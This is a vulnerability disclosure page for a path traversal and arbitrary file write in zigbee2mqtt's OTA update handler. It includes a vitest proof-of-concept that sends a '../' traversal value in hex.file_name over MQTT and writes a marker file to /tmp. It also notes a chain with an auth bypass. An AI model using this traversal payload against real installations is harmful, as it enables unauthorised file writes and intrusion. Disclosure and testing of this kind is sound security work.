# zigbee2mqtt — OTA update hex.file_name path traversal, arbitrary file write (CAN-2026-2045587)

**MITRE CAN:** CAN-2026-2045587
**Evidence date:** 2026-12-10 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

## Description (as submitted to MITRE)

The OTA update handler passes the attacker-controlled hex.file_name value into file operations without path validation, allowing ../ traversal and arbitrary file write outside the intended directory. Verified with a vitest PoC (poc_ota_traversal.test.ts). Chained with CAN-2026-2045517 (auth_token bypass) this becomes an unauthenticated arbitrary file write. Vendor notified 2026-11-26.

---

## PoC test

```typescript
// PoC: OTA hex.file_name 路径穿越 —— 任意文件写（真实写入 /tmp）
import {afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi} from "vitest";
import * as data from "../mocks/data";
import {mockLogger} from "../mocks/logger";
import {events as mockMQTTEvents, mockMQTTPublishAsync} from "../mocks/mqtt";
import * as mockSleep from "../mocks/sleep";
import {flushPromises} from "../mocks/utils";
import {devices} from "../mocks/zigbeeHerdsman";

import {existsSync, readFileSync, rmSync} from "node:fs";
import {stringify} from "../../lib/util/stringify";
import {Controller} from "../../lib/controller";
import * as settings from "../../lib/util/settings";

const PROOF = "/tmp/ota_pwn_proof.txt";

describe("PoC: OTA hex.file_name traversal", () => {
    let controller: Controller;

    beforeAll(async () => {
        vi.useFakeTimers();
        mockSleep.mock();
        data.writeDefaultConfiguration();
        settings.reRead();
        controller = new Controller(vi.fn(), vi.fn());
        await controller.start();
        await flushPromises();
    });

    afterAll(async () => {
        mockSleep.restore();
        await controller?.stop();
        await flushPromises();
        vi.useRealTimers();
        rmSync(data.mockDir, {force: true, recursive: true});
    });

    beforeEach(async () => {
        const extension = controller.getExtension("OTAUpdate")! as any;
        extension.clearState?.();
        await vi.advanceTimersByTimeAsync(10000);
        mockMQTTPublishAsync.mockClear();
        mockLogger.error.mockClear();
        if (existsSync(PROOF)) rmSync(PROOF, {force: true});
        devices.bulb.updateOta?.mockImplementationOnce(
            async (_source: unknown) => [{fileVersion: 1}],
        );
    });

    afterEach(async () => {
        await flushPromises();
        await vi.advanceTimersByTimeAsync(5100);
    });

    it("hex.file_name=../../../../…/tmp/ota_pwn_proof.txt 逃逸 dataDir 任意写", async () => {
        const traversed = "../../../../../../../../tmp/ota_pwn_proof.txt";
        mockMQTTEvents.message(
            "zigbee2mqtt/bridge/request/device/ota_update/update",
            stringify({id: "bulb", hex: {data: "50574e", file_name: traversed}}),
        );
        await flushPromises();
        await vi.advanceTimersByTimeAsync(5100);

        expect(existsSync(PROOF)).toBe(true);
        expect(readFileSync(PROOF).toString("hex")).toBe("50574e"); // 'PWN'
    });
});
```
